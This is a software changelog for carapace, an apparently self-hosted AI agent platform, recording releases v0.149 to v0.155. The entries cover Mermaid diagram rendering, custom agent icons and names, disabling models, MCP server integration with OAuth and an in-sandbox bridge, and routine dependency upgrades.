  ([`0f527dc`](https://github.com/thiesgerken/carapace/commit/0f527dc3fb26d74a6b1510ea0969865a60ce11c7))

- ⬆️ chore: upgrade traefik:v3.7 Docker digest to ef751c6
  ([`d9a28cf`](https://github.com/thiesgerken/carapace/commit/d9a28cf847135ba0255bf35d4538539ee40dad7c))

## v0.155.0 (2026-08-26)


### ✨ Features


- ✨Merge pull request #269 from thiesgerken/feature/mermaid
  ([`0b762e5`](https://github.com/thiesgerken/carapace/commit/0b762e54c03d1d02e021eef1a51b43bb3cbdaabc))

- ✨ feat: Mermaid diagram rendering + bundled mermaid skill
  ([`0b762e5`](https://github.com/thiesgerken/carapace/commit/0b762e54c03d1d02e021eef1a51b43bb3cbdaabc))

### Other


- fix(ui): correct mermaid render lifecycle, download and security docs
  ([`6449b37`](https://github.com/thiesgerken/carapace/commit/6449b37dad8d68281422c120a094d701964ab672))

  Review findings from #269:

  - mermaid.render() removes any element carrying the id it is handed, so a
    fixed per-component id let concurrent renders (the undefined -> resolved
    theme transition on mount, and every token while streaming) delete each
    other's containers, and let a repeat render rip out the already-injected
    SVG. Every invocation now gets a fresh id and renders are serialized.
  - suppressErrorRendering keeps a failed draw from pinning its error graphic
    to document.body.
  - The whole async body is inside the queue's catch, so a failed chunk load
    surfaces as an error instead of an unhandled rejection.
  - The download anchor is attached to the document and the object URL is
    revoked in a later tick; revoking in the same tick aborts the download in
    Safari and Firefox.
  - securityLevel "strict" sanitizes the SVG with DOMPurify and blocks click
    callbacks, but does not disable HTML labels — corrected in the code
    comment, SKILL.md, flowchart.md and styling.md.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

- feat(ui): render mermaid diagrams, add bundled mermaid skill
  ([`aba592c`](https://github.com/thiesgerken/carapace/commit/aba592c89751b76435bef1409228927229c9a126))

  Fenced ```mermaid blocks now render as diagrams in the web UI (chat, tool output, knowledge browser). A rehype plugin rewrites the fence into a `data-mermaid` div before rehype-pretty-code can turn it into Shiki spans; the diagram component lazy-loads mermaid, so nothing is added to the initial bundle.

  While a reply streams, the fence is still incomplete and `mermaid.parse` fails — the component keeps showing the source instead of an error, and flips to the diagram once it parses. Rendering uses securityLevel "strict" since the source is LLM output. Each diagram gets a toolbar: source toggle, copy (source or SVG, depending on the view), and SVG download.

  The bundled `mermaid` skill teaches the agent when a diagram is worth drawing and how to write one that renders here, with per-type syntax references next to SKILL.md.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

## v0.154.3 (2026-08-26)


### Other


- Merge pull request #272 from thiesgerken/renovate/pnpm
  ([`107b3ad`](https://github.com/thiesgerken/carapace/commit/107b3adfc04fb3a20fc39f3425ae1c2db4c1775e))

### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 11.23.0
  ([`107b3ad`](https://github.com/thiesgerken/carapace/commit/107b3adfc04fb3a20fc39f3425ae1c2db4c1775e))

- ⬆️ chore: upgrade pnpm to 11.23.0
  ([`fea1f65`](https://github.com/thiesgerken/carapace/commit/fea1f6594bf84e3fc83bf6cbebcde65d8543e747))

## v0.154.2 (2026-08-26)


### Other


- Merge pull request #268 from thiesgerken/renovate/all-routine-dependencies
  ([`9da980f`](https://github.com/thiesgerken/carapace/commit/9da980f42c9d3af7ab8552d343d6fa3f8400cb41))

- Merge pull request #271 from thiesgerken/pnpm-automerge
  ([`5e8f83e`](https://github.com/thiesgerken/carapace/commit/5e8f83e8c5acabdd716a459b0135ec93571294d8))

  Automerge pnpm minor and patch updates

- Automerge pnpm minor and patch updates
  ([`f87fe41`](https://github.com/thiesgerken/carapace/commit/f87fe41f5c0f753f6988f330b97637167cb28b9d))

  pnpm ships a minor every couple of weeks and the bumps are routine, so they were arriving as review-and-click PRs for no gain. The groupName also splits them out of the grouped update PR, which otherwise blocks automerge on every other dep in the group being automergeable too.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`9da980f`](https://github.com/thiesgerken/carapace/commit/9da980f42c9d3af7ab8552d343d6fa3f8400cb41))

- ⬆️ chore: upgrade all routine dependency updates
  ([`08eb5fa`](https://github.com/thiesgerken/carapace/commit/08eb5fa37bc40027cb6c07f32c05834b87002cdb))

## v0.154.1 (2026-08-25)


### Other


- Merge pull request #264 from jkuball/fix/persist-chat-drafts
  ([`8af70b2`](https://github.com/thiesgerken/carapace/commit/8af70b24f38e33d2fe6b1d4b8ed67a0f2a7c80ce))

- Merge branch 'main' into fix/persist-chat-drafts
  ([`e89a682`](https://github.com/thiesgerken/carapace/commit/e89a6820fa8c87cc51f21592d8fe940c3d40ac32))

### 🐛 Bug Fixes


- 🐛 fix: persist chat drafts per session
  ([`8af70b2`](https://github.com/thiesgerken/carapace/commit/8af70b24f38e33d2fe6b1d4b8ed67a0f2a7c80ce))

## v0.154.0 (2026-08-25)


### Other


- Merge pull request #267 from thiesgerken/fix/pin-gitpython
  ([`4e3ddc5`](https://github.com/thiesgerken/carapace/commit/4e3ddc559518b61e2e8cbae1861a6794836818b3))

- Merge branch 'main' into fix/persist-chat-drafts
  ([`528a605`](https://github.com/thiesgerken/carapace/commit/528a605123467bedb113ded3035034398e093729))

- Merge pull request #254 from thiesgerken/renovate/lock-file-maintenance
  ([`4deef5e`](https://github.com/thiesgerken/carapace/commit/4deef5ecd46a47b392bed522792a57fbaefbd67b))

- Merge pull request #263 from thiesgerken/worktree-agent-icon
  ([`5bbf992`](https://github.com/thiesgerken/carapace/commit/5bbf9923bd0c0fb8435b95a13aafa2d476f4e790))

- Merge branch 'main' into fix/persist-chat-drafts
  ([`ea406b8`](https://github.com/thiesgerken/carapace/commit/ea406b83c4fd19fc1835e5530b964bdeedfc6f42))

- Merge pull request #265 from thiesgerken/renovate/all-routine-dependencies
  ([`dfd2cef`](https://github.com/thiesgerken/carapace/commit/dfd2ceff72ea77b6aabe65930c2f70ef7ee6c6b0))

### 🐛 Bug Fixes


- 🐛 fix: pin gitpython below 3.1.60 for semantic release
  ([`4e3ddc5`](https://github.com/thiesgerken/carapace/commit/4e3ddc559518b61e2e8cbae1861a6794836818b3))

- 🐛 fix: pin gitpython below 3.1.60 for semantic release
  ([`63b879d`](https://github.com/thiesgerken/carapace/commit/63b879db19a44bf211eb86e5af1d41ba885fd3a4))

  GitPython 3.1.60 removed Actor.name_email_regex, which python-semantic-release 10.6.1 still uses to validate commit_author, so every release run has failed at config load since that release.

  The psr action builds its image with an unpinned `gitpython ~= 3.0` and offers no way to constrain it, so run the CLI through uv instead, where the constraint fits. psr writes the job outputs itself, so `released` and `version` keep working.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

- 🐛 fix: accept flag emoji as agent icons and bound the value
  ([`8aa8b30`](https://github.com/thiesgerken/carapace/commit/8aa8b30715d4a8ecd9d7bdf496de16f3968937f3))

  A flag is two regional indicators, which the emoji counter read as two separate emoji, so bundled flags were rejected by the API even though the input field offered them. Treat the second indicator as continuing the first.

  Also bound the length: joiners only re-armed the continuation flag, so a single emoji padded with them counted as one and was stored verbatim. The error message now states what is actually enforced — whether an emoji has a bundled asset is still not checked here.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

- 🐛 fix: apply the agent name and icon without a reload
  ([`d987ec8`](https://github.com/thiesgerken/carapace/commit/d987ec8549ba916d0745d6c0bde553292c9ad19d))

  Three review findings:

  - The shell only fetched /auth/me on connect, so the sidebar and favicon kept
    the pre-save values until F5. Expose a refresh and call it after saving.
  - agent_icon was clamped only by the input field, so the API stored arbitrary
    text verbatim. Reject anything that is not exactly one emoji, counting a ZWJ
    sequence, keycap or skin tone modifier as part of its base.
  - icon.svg was still an app/ file convention, so its rel="icon" link only
    stayed away because metadata.icons was non-empty. Move it to public/ next to
    favicon.ico, which makes the single-declaration comment structural.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

- 🐛 fix: make the agent icon the only favicon declaration
  ([`503e4a3`](https://github.com/thiesgerken/carapace/commit/503e4a3663dd6bf131c931268465d11d69058fff))

  The sidebar rendered the custom emoji while the tab kept the default, because the auto-emitted favicon.ico link competed with the one carrying the agent icon and browsers pick between them by their own rules. Move favicon.ico to public/ so no link is emitted for it — it still serves as the implicit /favicon.ico — and own the remaining link outside React.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

- 🐛 fix: use the agent name in every document title
  ([`9781467`](https://github.com/thiesgerken/carapace/commit/9781467a9b330fbce1ba18347d9158c0fc9f5568))

  Four routes set document.title independently, all hardcoding the product name, so the chat, settings and knowledge views overwrote whatever the app shell had put there. Route them through a shared useBrand() hook instead of re-asserting the title from the layout, which could never win the race.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

- 🐛 fix: render the favicon link through React
  ([`1a44df8`](https://github.com/thiesgerken/carapace/commit/1a44df8c35465d5cbce3b5c2aca3fa757df6fb01))

  Removing the metadata icon links imperatively deleted DOM nodes React owns, crashing its commit phase with "finishedRoot.parentNode is null". Render the link from the app shell instead and let React hoist it, and drop the static icon declarations so the per-user one is the only rel="icon" candidate besides the .ico fallback.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

- 🐛 fix: keep the default favicon links when no agent icon is set
  ([`1c0bfe7`](https://github.com/thiesgerken/carapace/commit/1c0bfe792b3f55727339b56248734f3d55d98dac))

  Stripping every icon link unconditionally also dropped the .ico and PNG fallbacks for users on the default, so only take over once a custom icon resolves — and keep the override afterwards so clearing it does not leave the stale emoji in place.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

### ⬆️ Dependencies


- ⬆️ chore: Lock file maintenance
  ([`4deef5e`](https://github.com/thiesgerken/carapace/commit/4deef5ecd46a47b392bed522792a57fbaefbd67b))

- ⬆️ chore: Lock file maintenance
  ([`0aad6b6`](https://github.com/thiesgerken/carapace/commit/0aad6b6418c5b9dc14cb43cd2d310f0151d07685))

- ⬆️ chore: relock backend dependencies
  ([`1d6659c`](https://github.com/thiesgerken/carapace/commit/1d6659c0f591ee2d43d1f743d817d8a7942dda3b))

  anthropic 1.0.0 dropped httpx support and now rejects any http_client that is not an httpx2.AsyncClient, so retry_http_client() moves to httpx2 plus AsyncHTTPX2TenacityTransport (also clears the pydantic-ai v3 deprecation warnings on the OpenAI/OpenRouter providers).

  pydantic-ai 2.34 adds SpeechPart to the response-part union; token counting handles it via its transcript.

  Notable bumps: anthropic 0.117->1.0, openai 2.46->3.3, pydantic-ai 2.13->2.34, starlette 1.3->1.6, cryptography 49->50, fastapi 0.139->0.141, ruff 0.15->0.16 (new RUF036 fix in model_selection.py).

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

- ⬆️ chore: upgrade all routine dependency updates
  ([`dfd2cef`](https://github.com/thiesgerken/carapace/commit/dfd2ceff72ea77b6aabe65930c2f70ef7ee6c6b0))

- ⬆️ chore: upgrade all routine dependency updates
  ([`a81d9e4`](https://github.com/thiesgerken/carapace/commit/a81d9e41eb0509fd66c029aff50b9b9d03c087d5))

### ✨ Features


- ✨ feat: custom agent icon; keep tab title on navigation
  ([`5bbf992`](https://github.com/thiesgerken/carapace/commit/5bbf9923bd0c0fb8435b95a13aafa2d476f4e790))

- ✨ feat: custom agent icon; keep tab title on navigation
  ([`fcc7da3`](https://github.com/thiesgerken/carapace/commit/fcc7da3f288a4c7014d1f18cfc71844be0642e5d))

  Adds a per-user `agent_icon` setting (a single emoji) that drives the favicon and the sidebar logo, resolved against the already-bundled twemoji assets.

  Also fixes the tab title falling back to "carapace": Next re-applies the static route metadata on every client-side navigation, so the effect has to depend on the pathname too.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

- ✨⬆️Merge pull request #266 from thiesgerken/chore/relock-backend-deps
  ([`5a18f8a`](https://github.com/thiesgerken/carapace/commit/5a18f8ab882ed42d5f3ee91125acb31b62a30579))

- ✨⬆️ chore: relock backend dependencies
  ([`5a18f8a`](https://github.com/thiesgerken/carapace/commit/5a18f8ab882ed42d5f3ee91125acb31b62a30579))

### 💄 UI/UX


- 💄 feat: keep the product identity in platform administration
  ([`741614a`](https://github.com/thiesgerken/carapace/commit/741614a8cf06c5c6ff1b3a111c6d9b921880293a))

  The platform model and user views administer the deployment rather than the user's own agent, so the tab there shows the carapace name and turtle. The sidebar resolves its own icon so it keeps showing the agent on every route.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

- 💄 feat: preview and clamp the agent icon input
  ([`fedfab4`](https://github.com/thiesgerken/carapace/commit/fedfab4df68a25cc0d03a6acc7ed35ec5aa44501))

  The icon only renders if it resolves to a bundled emoji SVG, so show the resolved asset next to the field (dimmed default when it does not resolve) and drop non-emoji input instead of storing a value that silently falls back.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

## v0.153.3 (2026-08-25)


### Other


- Merge pull request #260 from thiesgerken/renovate/all-routine-dependencies
  ([`40737e1`](https://github.com/thiesgerken/carapace/commit/40737e167c90573016620b275b83fa71f20d750b))

### ⬆️ Dependencies


- ⬆️ chore: upgrade docker.io/library/nginx:1.31.4 Docker digest to 0d4374c
  ([`40737e1`](https://github.com/thiesgerken/carapace/commit/40737e167c90573016620b275b83fa71f20d750b))

- ⬆️ chore: upgrade docker.io/library/nginx:1.31.4 Docker digest to 0d4374c
  ([`08c6f6d`](https://github.com/thiesgerken/carapace/commit/08c6f6d17a19d72dbdb6129b434d181d836040ba))

### 🐛 Bug Fixes


- 🐛 fix: address review findings on chat draft persistence
  ([`3171b23`](https://github.com/thiesgerken/carapace/commit/3171b23352b874ac6cdf4c05baf75470046a91b7))

  - resize the textarea on mount so a restored multi-line draft is not
    rendered one line tall until the next keystroke
  - guard the draft helpers against a throwing sessionStorage, since they
    now run on every keystroke rather than once
  - assert on the store directly in the test, getChatDraft cannot tell a
    stored empty string from a missing key
  - note why ChatView is keyed by session id

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

- 🐛 fix: persist chat drafts per session
  ([`db1ac97`](https://github.com/thiesgerken/carapace/commit/db1ac97c121aba4a3a4b61701e3818450ebc0f30))

## v0.153.2 (2026-08-24)


### 🐛 Bug Fixes


- 🐛Merge pull request #262 from thiesgerken/fix/261-lazy-model-construction
  ([`89be0f9`](https://github.com/thiesgerken/carapace/commit/89be0f9c24a820c5093d0dc68208860200af7fa5))

- 🐛 fix: start server without provider credentials
  ([`89be0f9`](https://github.com/thiesgerken/carapace/commit/89be0f9c24a820c5093d0dc68208860200af7fa5))

- 🐛 fix: cache the lazily built default agent model
  ([`0a905e6`](https://github.com/thiesgerken/carapace/commit/0a905e65ff1a413bb6b639ba4802c73a0abe144d))

  _build_deps runs once per turn and the default branch cached nowhere, so every message built a fresh provider client (each with its own httpx.AsyncClient) that was never closed. Store the first resolve on the engine; apply_platform_model_config still replaces it when an admin edits the catalog.

  Also mark the ANTHROPIC_API_KEY line in the Kubernetes quick start as the optional part, instead of contradicting the command below it.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

- 🐛 fix: start server without provider credentials
  ([`6970a72`](https://github.com/thiesgerken/carapace/commit/6970a724646dd9503c2a19a6fe196a946ae27fdc))

  A fresh install crash-looped when no ANTHROPIC_API_KEY was set: the lifespan eagerly built the default agent model before an admin could configure another provider. Drop the eager construction (SessionEngine already resolves lazily), and fall back to a placeholder key when a provider refuses to construct without one, so keyless Anthropic-compatible endpoints work and a genuinely missing key fails as a provider auth error on the first request instead of at startup.

  Closes #261

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

### Other


- ✅ test: cover server startup without provider credentials
  ([`a836689`](https://github.com/thiesgerken/carapace/commit/a8366899cdbfa861032f1c4e51e9232cdf16681b))

  Extract the lifespan stub harness into a helper and add a second case that runs the real model factory with ANTHROPIC_API_KEY unset, asserting the lifespan completes and hands SessionEngine no eagerly-built model.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

## v0.153.1 (2026-08-22)


### Other


- Merge pull request #252 from thiesgerken/renovate/all-routine-dependencies
  ([`6aba338`](https://github.com/thiesgerken/carapace/commit/6aba33869c6d62c3aa6cc46d7464131a34695cac))

- Merge pull request #256 from thiesgerken/renovate/jsdom-30.x
  ([`a679def`](https://github.com/thiesgerken/carapace/commit/a679def7c31e04d4f3ccd6bfbab59d83a3993be5))

- Merge pull request #253 from thiesgerken/renovate/pnpm-11.x
  ([`740b413`](https://github.com/thiesgerken/carapace/commit/740b413a0b9581e5391c46ce5a1eb351ef328abd))

- Merge pull request #257 from thiesgerken/renovate/j178-prek-action-3.x
  ([`4131056`](https://github.com/thiesgerken/carapace/commit/4131056fb90984bd42c5a2101583adf916c87906))

- Merge pull request #259 from thiesgerken/renovate/astral-sh-setup-uv-10.x
  ([`544a192`](https://github.com/thiesgerken/carapace/commit/544a19222c53badac6425baf5bed690ed9087ceb))

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`6aba338`](https://github.com/thiesgerken/carapace/commit/6aba33869c6d62c3aa6cc46d7464131a34695cac))

- ⬆️ chore: upgrade all routine dependency updates
  ([`9b047df`](https://github.com/thiesgerken/carapace/commit/9b047df3392e6fca282d0ee9b4e6fd41b0149858))

- ⬆️ chore: upgrade jsdom to 30.0.1
  ([`a679def`](https://github.com/thiesgerken/carapace/commit/a679def7c31e04d4f3ccd6bfbab59d83a3993be5))

- ⬆️ chore: upgrade jsdom to 30.0.1
  ([`7f93207`](https://github.com/thiesgerken/carapace/commit/7f93207e8cc5010333ff736952fc246e70b621ab))

- ⬆️ chore: upgrade pnpm to 11.22.0
  ([`740b413`](https://github.com/thiesgerken/carapace/commit/740b413a0b9581e5391c46ce5a1eb351ef328abd))

- ⬆️ chore: upgrade pnpm to 11.22.0
  ([`5dedf73`](https://github.com/thiesgerken/carapace/commit/5dedf73cad0cfa27a9cef162b4a091cf2197aaff))

- ⬆️ chore: upgrade j178/prek-action action to v3.0.0
  ([`4131056`](https://github.com/thiesgerken/carapace/commit/4131056fb90984bd42c5a2101583adf916c87906))

- ⬆️ chore: upgrade j178/prek-action action to v3.0.0
  ([`ee25c05`](https://github.com/thiesgerken/carapace/commit/ee25c056c5a293c2b680e2a5990b0a3da2db3c9d))

- ⬆️ chore: upgrade astral-sh/setup-uv action to v10.0.1
  ([`544a192`](https://github.com/thiesgerken/carapace/commit/544a19222c53badac6425baf5bed690ed9087ceb))

- ⬆️ chore: upgrade astral-sh/setup-uv action to v10.0.1
  ([`63a452c`](https://github.com/thiesgerken/carapace/commit/63a452c447c87a259fe6740c3018c8360a05e84e))

## v0.153.0 (2026-08-01)


### ✨ Features


- ✨Merge pull request #258 from thiesgerken/feat/disable-models
  ([`8b2e62c`](https://github.com/thiesgerken/carapace/commit/8b2e62c47ebdf5ef6b53708cb6753f41a397a8b3))

- ✨ feat: disable individual models
  ([`8b2e62c`](https://github.com/thiesgerken/carapace/commit/8b2e62c47ebdf5ef6b53708cb6753f41a397a8b3))

- ✨ feat: disable individual models
  ([`ea7e432`](https://github.com/thiesgerken/carapace/commit/ea7e4329f0ca249db2a6022b040ea84692b3754b))

  Adds an `enabled` flag to the model catalog (default true, so new and existing rows stay enabled). Disabled models are hidden from every picker — /api/models, user settings, the /models command, and the admin default-model pickers — and rejected at inference time.

  No silent fallback: a session whose agent/sentinel/title/compaction override points at a disabled model fails the turn with "agent model 'x' is disabled — select another model" instead of quietly switching to the platform default. Enforced both at turn start (assert_models_enabled, since only the agent model is re-resolved per turn) and in resolve_available_model_entry, which every model creation goes through.

  Platform defaults cannot be disabled: AgentConfig rejects the save, so the admin sees the error instead of every session breaking.

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

### Other


- 🌐 i18n(frontend): clarify model enabled hint
  ([`1658ee2`](https://github.com/thiesgerken/carapace/commit/1658ee2334cd756cf76de26192b16d42d9b81981))

  Co-Authored-By: Claude Opus 5 <noreply@anthropic.com>

## v0.152.0 (2026-07-24)


### ✨ Features


- ✨ feat: customizable per-user agent name
  ([`69a1af5`](https://github.com/thiesgerken/carapace/commit/69a1af556331e4b57ab0d05f3c7d71b539056e83))

  Adds an optional agent name in user preferences (stored on UserConfig). When set, it replaces "carapace" in the browser tab title, sidebar brand, mobile header, chat empty state, and message-box placeholder. Flows to the frontend via /auth/me config, so no extra request app-wide. Empty falls back to the default brand.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

## v0.151.0 (2026-07-21)


### ✨ Features


- ✨ feat(frontend): open duplicated model rows and suffix their name
  ([`c1893f3`](https://github.com/thiesgerken/carapace/commit/c1893f355db05ae40c68d3c1a451230a2432ef1a))

  Copies now land as "<name> (copy)" (and "<id> (copy)" when the id is explicit) and start expanded so they are ready to edit.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(frontend): copy name and id when duplicating a model
  ([`58c37ba`](https://github.com/thiesgerken/carapace/commit/58c37bad0f9c38c7f0b0da0ceaebb91246631b34))

  Keeps the duplicate collapsed like any other row instead of forcing an expanded incomplete draft; only the stored secret is dropped.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(frontend): duplicate button for platform models
  ([`11e262c`](https://github.com/thiesgerken/carapace/commit/11e262ca85e1c7f041f8aee24c3fd690072292e2))

  Clones a model row into a new unsaved draft at the top of the catalog, clearing name/id/secret so it opens expanded and cannot collide with the source id.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### Other


- remove worktrees
  ([`8720780`](https://github.com/thiesgerken/carapace/commit/87207807308c8b05a6300fc67eda1d87db24053b))

## v0.150.2 (2026-07-21)


### Other


- Merge remote-tracking branch 'origin/main'
  ([`8896a62`](https://github.com/thiesgerken/carapace/commit/8896a62ab60c21259288f31e5125a5b03dcdf3a2))

## v0.150.1 (2026-07-21)


### 💄 UI/UX


- 💄 fix(frontend): clean rendering for skill MCP tool-call rows
  ([`cf2a491`](https://github.com/thiesgerken/carapace/commit/cf2a49181fdf6126ef5d2e8296c5b74526e4007f))

  MCP calls arrive as `mcp:<server>:<tool>` with the gate's internal args (url/skill/server/tool) mirrored in. The row dumped all of that raw. Now it shows a Plug icon, a `<server> · <tool>` label, and summarizes only the actual tool arguments (args.args).

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛 fix(knowledge): distinguish unconfigured vault backend from missing secret
  ([`6868942`](https://github.com/thiesgerken/carapace/commit/6868942477c209b981a1f10175e7cc48a203fbcb))

  The skill viewer showed a red "absent" X for every vault_path when the file credential backend was disabled (CARAPACE_ALLOW_FILE_CREDENTIAL_BACKEND unset), falsely implying the secret was missing. _resolve now raises UnknownBackendError (KeyError subclass) for an unregistered/disabled backend; resolve_vault_status maps it to a new muted "unconfigured" status instead of "absent".

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

## v0.150.0 (2026-07-21)


### ✨ Features


- ✨Merge pull request #250 from thiesgerken/feature/skill-mcp-vault-status
  ([`5d2c18f`](https://github.com/thiesgerken/carapace/commit/5d2c18fca61a5ca8e8c5cbbb096cddee3d4b7839))

- ✨ feat(knowledge): vault-presence status + OAuth provisioning hint in the viewer
  ([`5d2c18f`](https://github.com/thiesgerken/carapace/commit/5d2c18fca61a5ca8e8c5cbbb096cddee3d4b7839))

- ✨ feat(knowledge): vault-presence status for skill secret refs
  ([`01b7dd9`](https://github.com/thiesgerken/carapace/commit/01b7dd922c797e95063ffaaf45ec31bdad831d7e))

  The knowledge viewer now shows, per secret a skill references (credential vault_paths + MCP auth vault_paths), whether it exists in the user's vault: a green check (present), red cross (absent), or muted alert (vault unreachable). Lookup is metadata-only (never values), one fetch_metadata per ref, and best-effort — a down vault never blocks browsing.

  For OAuth MCP servers whose token isn't present, the card shows a short provisioning hint pointing at scripts/mcp_oauth_blob.py (the deferred interactive "populate" button's stand-in).

  - browse endpoint enriches skill listings with vault_status via the
    per-user credential registry
  - knowledge-view renders a VaultBadge next to each ref + oauth hint
  - en/de strings; TS gains SkillMcpOAuthAuth

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨Merge pull request #249 from thiesgerken/feature/skill-mcp-oauth
  ([`754fac0`](https://github.com/thiesgerken/carapace/commit/754fac040f4b59cf943f76bccb127fea984f508e))

- ✨ feat(skills): OAuth auth for MCP servers + vault write-back
  ([`754fac0`](https://github.com/thiesgerken/carapace/commit/754fac040f4b59cf943f76bccb127fea984f508e))

- ✨ feat(skills): OAuth auth for MCP servers + vault write-back
  ([`e170878`](https://github.com/thiesgerken/carapace/commit/e17087805311dfe39699b2281d36e17ba5d59970))

  Add `type: oauth` to skill MCP auth. The vault entry holds a JSON OAuth state blob; carapace injects the access token, refreshes it via the refresh-token grant when missing / near expiry / rejected (401), and writes the rotated blob back to the vault.

  - VaultBackend gains write(); implemented for Bitwarden (read-modify-write
    the item's login password via bw serve PUT) and the file backend
    (.env line-edit / YAML round-trip). Registry + session view route it.
  - _VaultOAuth (httpx.Auth): proactive refresh + 401 retry + write-back,
    guarded by a lock; prewarm() surfaces auth errors at activation.
  - Graceful degradation: use_skill now eagerly connects/enumerates each
    declared MCP server and reports per-server status; a failing server no
    longer aborts activation — the skill loads and the agent is told which
    <server>_* tools are unavailable and why. Shared _build_one_mcp_toolset
    backs both activation prewarm and the dynamic-toolset factory.
  - scripts/mcp_oauth_blob.py assembles the blob; docs/skills.md documents
    the oauth variant, out-of-band bootstrap, and write-back requirement.

  Initial authorization (DCR+PKCE browser login) stays out-of-band; carapace only refreshes. Bitwarden write path needs validation against a live bw serve.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### Other


- Merge branch 'feature/skill-mcp-oauth' into feature/skill-mcp-vault-status
  ([`b025f3c`](https://github.com/thiesgerken/carapace/commit/b025f3c16e35bfaf775b55dac9f11e830735afb9))

- Merge branch 'feature/skill-mcp-stdio-bridge' into feature/skill-mcp-oauth
  ([`2932efa`](https://github.com/thiesgerken/carapace/commit/2932efae15d32a9147eec38501d73495eb420b7c))

  # Conflicts: #	src/carapace/agent/tools.py

## v0.149.0 (2026-07-21)


### ✨ Features


- ✨Merge pull request #247 from thiesgerken/feature/skill-mcp-stdio-bridge
  ([`c6c0f0a`](https://github.com/thiesgerken/carapace/commit/c6c0f0a1c1ac5852d3e9ece8e00706adb39d96c4))

- ✨ feat(skills): stdio MCP servers via an in-sandbox bridge
  ([`c6c0f0a`](https://github.com/thiesgerken/carapace/commit/c6c0f0a1c1ac5852d3e9ece8e00706adb39d96c4))

- ✨ feat(skills): stdio MCP servers via an in-sandbox bridge
  ([`104def2`](https://github.com/thiesgerken/carapace/commit/104def21c930b6275fa9e573c7857d1c7a7c9447))

  Skills can now declare stdio MCP servers (metadata.carapace.mcp with `command` instead of `url`). The server process runs inside the sandbox, spawned once per operation (enumerate at activation, one spawn per call) by a baked-in `carapace-mcp-bridge` — stateless, matching mcp2cli's process model, so nothing about the sandbox's concurrency/lifecycle model changes.

  Unlike driving mcp2cli through a shell alias, tools are registered as real typed pydantic-ai tools built from the server's own JSON Schemas (Tool.from_schema), which fixes the agent's discovery/understanding struggles. Skills that need OAuth, stateful sessions, or custom output shaping can still wrap a server with mcp2cli + a command alias.

  - SkillMcpDecl: url (HTTP) xor command (stdio); stdio servers inherit
    the skill's context-injected credentials, so `auth` is HTTP-only
  - bridge speaks MCP over stdio (mcp SDK), emits a marked JSON envelope
    recoverable from merged stderr; args/server passed base64
  - each call gated by the sentinel as mcp:<server>:<tool>; oversized
    results spill to file — shared with the HTTP path
  - exec credential/domain/tunnel injection factored into
    _collect_context_injection, reused by the bridge
  - knowledge viewer + use_skill badge render stdio decls
  - sandbox image: dedicated /opt/carapace-mcp venv + bridge script

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨Merge pull request #244 from thiesgerken/feature/skill-mcp-connections
  ([`719037d`](https://github.com/thiesgerken/carapace/commit/719037d9f999905f2e1c95f36617cd54f2519112))

- ✨ feat(skills): declare MCP server connections in skill metadata
  ([`719037d`](https://github.com/thiesgerken/carapace/commit/719037d9f999905f2e1c95f36617cd54f2519112))

- ✨ feat(knowledge): render skill MCP servers in the knowledge viewer
  ([`bf68450`](https://github.com/thiesgerken/carapace/commit/bf68450709081a5bdea3ad1e2a4482d72bf75258))

  The viewer already serves the full SkillCarapaceConfig, so mcp entries flow through automatically — add the TS type, a Plug-icon section (name, url, auth type + vault path), and en/de labels.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(skills): declare MCP server connections in skill metadata
  ([`1ea0f43`](https://github.com/thiesgerken/carapace/commit/1ea0f430a8772a9e18db7c299d6203ead33a19e9))

  Skills can now declare MCP servers under metadata.carapace.mcp. While a skill is active, each server's tools are exposed to the agent as regular tools named <server>_<tool>, backed by pydantic-ai's MCPToolset over streamable HTTP.

  - declared servers are part of the use_skill approval (gate payload,
    context grant, sentinel action log, frontend badge)
  - every MCP tool call routes through the sentinel gate with the usual
    escalate-to-user path, shown as mcp:<server>:<tool>
  - oversized text results spill to a sandbox file like exec output
  - bearer-token auth reads from the vault (auth is a tagged union so
    oauth can be added later); tokens cache in the session credential
    cache and re-fetch on miss

  Co-Authored-By: Claude Fable 5 <noreply@anthropic.com>

### Other


- Merge branch 'feature/skill-mcp-connections' into feature/skill-mcp-stdio-bridge
  ([`8dda728`](https://github.com/thiesgerken/carapace/commit/8dda728be04857b6ec7db4887209c0a422ffa3aa))

  # Conflicts: #	src/carapace/agent/tools.py

- 🔀 Merge main into feature/skill-mcp-connections
  ([`832b334`](https://github.com/thiesgerken/carapace/commit/832b3340457ac14871b5e5f8cb9e0dca4f395ee1))

### 🐛 Bug Fixes


- 🐛 fix(agent): narrow MCP decl url for pyrefly
